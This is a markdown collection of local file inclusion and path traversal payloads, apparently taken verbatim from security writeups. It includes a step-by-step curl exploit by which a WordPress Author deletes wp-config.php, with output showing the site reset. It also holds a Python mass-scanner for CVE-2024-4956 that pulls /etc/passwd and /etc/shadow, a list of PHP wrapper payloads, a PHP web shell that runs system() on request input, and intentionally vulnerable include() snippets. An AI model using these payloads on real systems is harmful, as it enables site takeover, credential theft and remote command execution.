# Payloads — lfi

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. Author  arbitrary file deletion anywhere on disk (site takeover) via `POST /wp/v2/media/<id>/finalize` poisoning `_wp_attachment_metadata`
- Source: `telegram writeups (verbatim excerpts)`

```
function wp_is_client_side_media_processing_enabled(): bool {
	// This is due to SharedArrayBuffer requiring a secure context.
	$host    = strtolower( (string) strtok( $_SERVER['HTTP_HOST'] ?? '', ':' ) );
	$enabled = ( is_ssl() || 'localhost' === $host || str_ends_with( $host, '.localhost' ) );
	...
	return (bool) apply_filters( 'wp_client_side_media_processing_enabled', $enabled );
```

## 2. Author  arbitrary file deletion anywhere on disk (site takeover) via `POST /wp/v2/media/<id>/finalize` poisoning `_wp_attachment_metadata`
- Source: `telegram writeups (verbatim excerpts)`

```
function gutenberg_is_client_side_media_processing_enabled() {
	/**
	 * Filters whether client-side media processing is enabled.
	 * ...
	 */
	return apply_filters( 'wp_client_side_media_processing_enabled', true );
}
```

## 3. Author  arbitrary file deletion anywhere on disk (site takeover) via `POST /wp/v2/media/<id>/finalize` poisoning `_wp_attachment_metadata`
- Source: `telegram writeups (verbatim excerpts)`

```
if ( 'original' === $image_size || 'scaled' === $image_size ) {
				// Skip malformed entries so a bad payload cannot blank out the
				// main file metadata.
				if ( empty( $sub_size['file'] ) ) {
					continue;
				}
				...
				$metadata['file']     = $sub_size['file'];      // :806  <-- top-level path, verbatim
```

## 4. Author  arbitrary file deletion anywhere on disk (site takeover) via `POST /wp/v2/media/<id>/finalize` poisoning `_wp_attachment_metadata`
- Source: `telegram writeups (verbatim excerpts)`

```
$ curl -s -b author.jar "http://localhost:8356/wp-admin/media-upload.php?tab=library" | grep -oE "imageEdit\.open\([^)]*\)"
imageEdit.open( 8, "72cf52ebf1" )
```

## 5. Author  arbitrary file deletion anywhere on disk (site takeover) via `POST /wp/v2/media/<id>/finalize` poisoning `_wp_attachment_metadata`
- Source: `telegram writeups (verbatim excerpts)`

```
function path_join( $base, $path ) {
	if ( path_is_absolute( $path ) ) {
		return $path;
	}
	return rtrim( $base, '/' ) . '/' . $path;
}
```

## 6. Author  arbitrary file deletion anywhere on disk (site takeover) via `POST /wp/v2/media/<id>/finalize` poisoning `_wp_attachment_metadata`
- Source: `telegram writeups (verbatim excerpts)`

```
AP=<author1 application password>
B=http://localhost:8356

# [1] Author uploads a real JPEG
curl -u "author1:$AP" -H "Content-Disposition: attachment; filename=zap4.jpg" \
     -H "Content-Type: image/jpeg" --data-binary @zap.jpg \
     -X POST "$B/?rest_route=/wp/v2/media"                       # 201, id=8

# [2] Poison one sub-size filename with the name of the file to destroy
curl -u "author1:$AP" -X POST -H "Content-Type: application/json" \
  -d '{"sub_sizes":[{"image_size":"thumbnail","file":"wp-config.php",
        "width":150,"height":150,"mime_type":"image/jpeg","filesize":1}]}' \
  "$B/?rest_route=/wp/v2/media/8/finalize"                        # 200

# [3] Read the image_editor-8 nonce WordPress prints to the Author, then launder
#     the poisoned entry into the protected _wp_attachment_backup_sizes meta
curl -b author.jar "$B/wp-admin/media-upload.php?tab=library"     # imageEdit.open( 8, "72cf52ebf1" )
curl -b author.jar -X POST "$B/wp-admin/admin-ajax.php" \
  -d 'action=image-editor&_ajax_nonce=72cf52ebf1&postid=8&do=save&target=all' \
  --data-urlencode 'history=[{"r":90}]'                           # 200 {"success":true,...}

# [4] Re-poison the top-level metadata['file'] to escape the uploads root
curl -u "author1:$AP" -X POST -H "Content-Type: application/json" \
  -d '{"sub_sizes":[{"image_size":"original","file":"../../x.jpg",
        "width":600,"height":400,"filesize":1}]}' \
  "$B/?rest_route=/wp/v2/media/8/finalize"                        # 200

# [5] Author deletes its OWN attachment
curl -u "author1:$AP" -X DELETE "$B/?rest_route=/wp/v2/media/8&force=true"   # 200
```

## 7. Author  arbitrary file deletion anywhere on disk (site takeover) via `POST /wp/v2/media/<id>/finalize` poisoning `_wp_attachment_metadata`
- Source: `telegram writeups (verbatim excerpts)`

```
upload HTTP 201
id=8
finalize1 HTTP 200
imageEdit.open( 8, "72cf52ebf1" )
image_editor-8 nonce = 72cf52ebf1
ajax HTTP 200
{"success":true,"data":{"fw":400,"fh":600,"thumbnail":"http:\/\/localhost:8356\/wp-content\/uploads\/2026\/07\/zap4-e1785187084677-150x150.jpg","msg":"Image saved"}}
array (
  'full-orig' =>
  array (
    'width' => 600,
    'height' => 400,
    'filesize' => 4607,
    'file' => 'zap4.jpg',
  ),
  'thumbnail-orig' =>
  array (
    'width' => 150,
    'height' => 150,
    'file' => 'wp-config.php',        <-- poisoned entry laundered into _wp_attachment_backup_sizes
    'mime-type' => 'image/jpeg',
    'filesize' => 1,
  ),
  'medium-orig' =>
  array (
    'file' => 'zap4-300x200.jpg',
    'width' => 300,
    'height' => 200,
    'mime-type' => 'image/jpeg',
    'filesize' => 1749,
  ),
)
finalize2 HTTP 200
=== before ===
0bb7f2692557e2187ad3fcfc58366c60  wp/wp-config.php
delete HTTP 200
=== after ===
ls: cannot access 'wp/wp-config.php': No such file or directory
GET / -> 302 redirect: http://localhost:8356/wp-admin/setup-config.php
```

## 8. Author  arbitrary file deletion anywhere on disk (site takeover) via `POST /wp/v2/media/<id>/finalize` poisoning `_wp_attachment_metadata`
- Source: `telegram writeups (verbatim excerpts)`

```
$ wp plugin list
name	status	  update	version
hello	inactive	none	1.7.2

$ wp eval 'echo get_post_type_object("attachment")->rest_controller_class; echo "\nversion=".$GLOBALS["wp_version"];'
WP_REST_Attachments_Controller
version=7.1-beta3-62828-src

$ curl -s "http://localhost:8357/?rest_route=/wp/v2" -o r.json
$ python3 -c "import json;d=json.load(open('r.json'));print(sorted(r for r in d['routes'] if 'media' in r))"
['/wp/v2/media', '/wp/v2/media/(?P<id>[\\d]+)', '/wp/v2/media/(?P<id>[\\d]+)/edit',
 '/wp/v2/media/(?P<id>[\\d]+)/finalize', '/wp/v2/media/(?P<id>[\\d]+)/post-process',
 '/wp/v2/media/(?P<id>[\\d]+)/sideload']
```

## 9. Potential directory traversal in OC\Files\Node\Folder
- Source: `telegram writeups (verbatim excerpts)`

```
public function getFullPath($path) {
		if (!$this->isValidPath($path)) {
			throw new NotPermittedException('Invalid path');
		}
		return $this->path . $this->normalizePath($path);
	}
```

## 10. POC — CVE-2024–4956 -Unauthenticated Path Traversal
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
import random
import argparse
from colorama import Fore, Style
green = Fore.GREEN
magenta = Fore.MAGENTA
cyan = Fore.CYAN
mixed = Fore.RED + Fore.BLUE
red = Fore.RED
blue = Fore.BLUE
yellow = Fore.YELLOW
white = Fore.WHITE
reset = Style.RESET_ALL
bold = Style.BRIGHT
colors = [green, cyan, blue]
random_color = random.choice(colors)
def banner():
    banner = f"""{bold}{random_color}
  ______     _______   ____   ___ ____  _  _     _  _   ___  ____   __   
 / ___\ \   / / ____| |___ \ / _ \___ \| || |   | || | / _ \| ___| / /_  
| |    \ \ / /|  _|     __) | | | |__) | || |_  | || || (_) |___ \| '_ \ 
| |___  \ V / | |___   / __/| |_| / __/|__   _| |__   _\__, |___) | (_) |
 \____|  \_/  |_____| |_____|\___/_____|  |_|      |_|   /_/|____/ \___/ 
                                                                         
__     __                _                      _____         _     
\ \   / /__ _ __ _   _  | |    __ _ _____   _  |_   _|__  ___| |__  
 \ \ / / _ \ '__| | | | | |   / _` |_  / | | |   | |/ _ \/ __| '_ \ 
  \ V /  __/ |  | |_| | | |__| (_| |/ /| |_| |   | |  __/ (__| | | |
   \_/ \___|_|   \__, | |_____\__,_/___|\__, |   |_|\___|\___|_| |_|
                 |___/                  |___/                       
                                                                                     
                    {bold}{white}@VeryLazyTech - Medium {reset}\n"""
                    
    return banner
def read_ip_port_list(file_path):
    with open(file_path, 'r') as file:
        lines = file.readlines()
    return [line.strip() for line in lines]
def make_request(ip_port, url_path):
    url = f"http://{ip_port}/{url_path}"
    try:
        response = requests.get(url, timeout=5) 
        return response.text
    except requests.RequestException as e:
        return None
def main(ip_port_list):
    for ip_port in ip_port_list:
        for url_path in ["%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F..%2F..%2F..%2F..%2F..%2F..%2F../etc/passwd", "%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F%2F..%2F..%2F..%2F..%2F..%2F..%2F../etc/shadow"]:
            response_text = make_request(ip_port, url_path)
            if response_text and "nexus:x:200:200:Nexus Repository Manager user:/opt/sonatype/nexus:/bin/false" not in response_text and "Not Found" not in response_text and "400 Bad Request" not in response_text and "root" in response_text:
                print(f"Address: {ip_port}")
                print(f"File Contents for passwd:\n{response_text}" if "passwd" in url_path else f"File Contents for shadow:\n{response_text}")
                break
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description=f"[{bold}{blue}Description{reset}]: {bold}{white}Vulnerability Detection and Exploitation tool for CVE-2024-4956", usage=argparse.SUPPRESS)
    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument("-u", "--url", type=str, help=f"[{bold}{blue}INF{reset}]: {bold}{white}Specify a URL or IP with port for vulnerability detection\n")
    group.add_argument("-l", "--list", type=str, help=f"[{bold}{blue}INF{reset}]: {bold}{white}Specify a list of URLs or IPs for vulnerability detection\n")
    args = parser.parse_args()
    
    if args.list:
        ip_port_list = read_ip_port_list(args.list)
        print(banner())
        main(ip_port_list)
    elif args.url:
        ip_port_list = [args.url]
        print(banner())
        main(ip_port_list)
    else:
        print(banner())
        parser.print_help()
```

## 11. Best Approach to LFI
- Source: `telegram writeups (verbatim excerpts)`

```
1    │  <?php
   2   │     $dbhost = "localhost";
   3   │     $dbuser = "root";
   4   │     $dbpass = "P@ssw0rd!23";
   5   │     $dbname = "armour_db";
   6   │     $connection = mysqli_connect($dbhost,$dbuser,$dbpass,$dbname);
   7   │
   8   │ ?>
```

## 12. Best Approach to LFI
- Source: `telegram writeups (verbatim excerpts)`

```
1. exiftool -comment=“your-payload” <filename.jpg/png/jpeg>
2. gifsicle < example.gif --comment “your comment” new_name.gif
```

## 13. What is LFI (Local File Inclusion) Vulnerability ?
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
  //get file name from user
   $file = $_GET['file'];
  //Reteieve file
 include(",/uploads/$file");
?>
```

## 14. Local File Inclusion Vulnerability in Email Attachment Feature
- Source: `telegram writeups (verbatim excerpts)`

```
POST /emails HTTP/1.1
Host: REDACTED.com
....
{"from":{"email":"email@email.com"},
"to":[{"email":"email2@email.com"}],
"body":"","subject":"example test",
"attachments":[{"file_name":"test.txt",
"file_url":"https://user-host.com/test.txt"}]}
```

## 15. The power of Client-Side Path Traversal: How I found and escalated 2 bugs through “../”
- Source: `telegram writeups (verbatim excerpts)`

```
[
  {
    "type":"iframe", 
    "url":"javascript:alert()"
  }
]
```

## 16. 🚀 Hacking a File Path Traversal Vulnerability: How I Retrieved **/etc/passwd** & Solved the Lab
- Source: `telegram writeups (verbatim excerpts)`

```
GET /image?filename=x.jpg HTTP/1.1  
Host: vulnerable-website.com
```

## 17. 🧠💥 From LFI to LFD: Exploiting PHP Wrappers &Countermeasures Like a Pro 🕵️♂️📂
- Source: `telegram writeups (verbatim excerpts)`

```
POST /index.php?page=php://input HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
```

## 18. 🧠💥 From LFI to LFD: Exploiting PHP Wrappers &Countermeasures Like a Pro 🕵️♂️📂
- Source: `telegram writeups (verbatim excerpts)`

```
php://filter/read=convert.base64-encode/resource=index.php
php://input
data:text/plain,<?php phpinfo(); ?>
zip://uploads/shell.zip#evil.php
phar://uploads/evil.phar
../../../../etc/passwd
/proc/self/environ
```

## 19. 🔍🧠 The Complete Guide to PHP Functions That Can Cause Local File Inclusion (LFI) Vulnerabilities 🚨💣
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
$page = $_GET['page'];
include("pages/" . $page . ".php");
?>
```

## 20. 📚🔐 The Ultimate Guide to Local File Inclusion (LFI) 🔍 — From Basics to Real-World Exploits & Bug Bounty Tips 💣💻
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
  // Example: dynamically include a page
  $page = $_GET['page'];           // e.g. ?page=home.php
  include("pages/" . $page);
?>
```

## 21. 📚🔐 The Ultimate Guide to Local File Inclusion (LFI) 🔍 — From Basics to Real-World Exploits & Bug Bounty Tips 💣💻
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
  // v1‐index.php
  // ------------------------------------------------------
  // A naive implementation:
  //
  //  The application expects a URL like:
  //      http://example.com/v1-index.php?page=home.php
  //  and will include pages/home.php
  // ------------------------------------------------------
$page = isset($_GET['page']) ? $_GET['page'] : 'home.php';
  // No validation, no sanitization:
  include("pages/" . $page);
?>
```

## 22. 📚🔐 The Ultimate Guide to Local File Inclusion (LFI) 🔍 — From Basics to Real-World Exploits & Bug Bounty Tips 💣💻
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
  $page = $_GET['page'];                    // ?page=../../../../etc/passwd%00.php
  include("pages/" . $page . ".php");
?>
```

## 23. 📚🔐 The Ultimate Guide to Local File Inclusion (LFI) 🔍 — From Basics to Real-World Exploits & Bug Bounty Tips 💣💻
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
  // pages/config/settings.php
  // (credentials for demonstration only)
  $db_host = 'localhost';
  $db_user = 'appuser';
  $db_pass = 'Sup3rS3cret!';
  $db_name = 'myapp';
?>
```

## 24. 📚🔐 The Ultimate Guide to Local File Inclusion (LFI) 🔍 — From Basics to Real-World Exploits & Bug Bounty Tips 💣💻
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
  // pages/config/settings.php
  $db_host = 'localhost';
  $db_user = 'appuser';
  $db_pass = 'Sup3rS3cret!';
  $db_name = 'myapp';
?>
```

## 25. 📚🔐 The Ultimate Guide to Local File Inclusion (LFI) 🔍 — From Basics to Real-World Exploits & Bug Bounty Tips 💣💻
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
  // vuln.php
  // --------
  // A minimal LFI‐vulnerable script:
  //
  //  - Accepts ?file=XYZ
  //  - Includes "includes/XYZ"
  //
  // No sanitization/whitelisting.
  // --------
$file = isset($_GET['file']) ? $_GET['file'] : 'home.html';
  // Danger: no filtering or whitelisting!
  include("includes/" . $file);
?>
```

## 26. How To Exploit File Inclusion Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
// include the file passed as GET parameter
if (isset($_GET['file'])) {
    include($_GET['file']);
}
// upload the file
if (isset($_FILES['file'])) {
    move_uploaded_file($_FILES['file']['tmp_name'], 'uploads/' . $_FILES['file']['name']);
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta http-equiv="X-UA-Compatible" content="ie=edge">
    <title>Document</title>
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.3.1/css/bootstrap.min.css" integrity="sha384-ggOyR0iXCbMQv3Xipma34MD+dH/1fQ784/j6cY/iJTQUOhcWr7x9JvoRxT2MZw1T" crossorigin="anonymous">
</head>
<body>
    <div class="container">
        <div class="row">
            <div class="col-md-6">
                <form action="" method="POST" enctype="multipart/form-data">
                    <div class="form-group">
                        <label for="file">Upload file</label>
                        <input type="file" class="form-control" name="file" id="file">
                    </div>
                    <button type="submit" class="btn btn-primary">Submit</button>
                </form>
            </div>
        </div>
    </div>
</body>
</html>
```

## 27. How To Exploit File Inclusion Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
if(isset($_REQUEST['cmd'])){
        echo "<pre>";
        $cmd = ($_REQUEST['cmd']);
        system($cmd);
        echo "</pre>";
        die;
}
?><?php if(isset($_REQUEST['cmd'])){ echo "<pre>"; $cmd = ($_REQUEST['cmd']); system($cmd); echo "</pre>"; die; } ?>
```
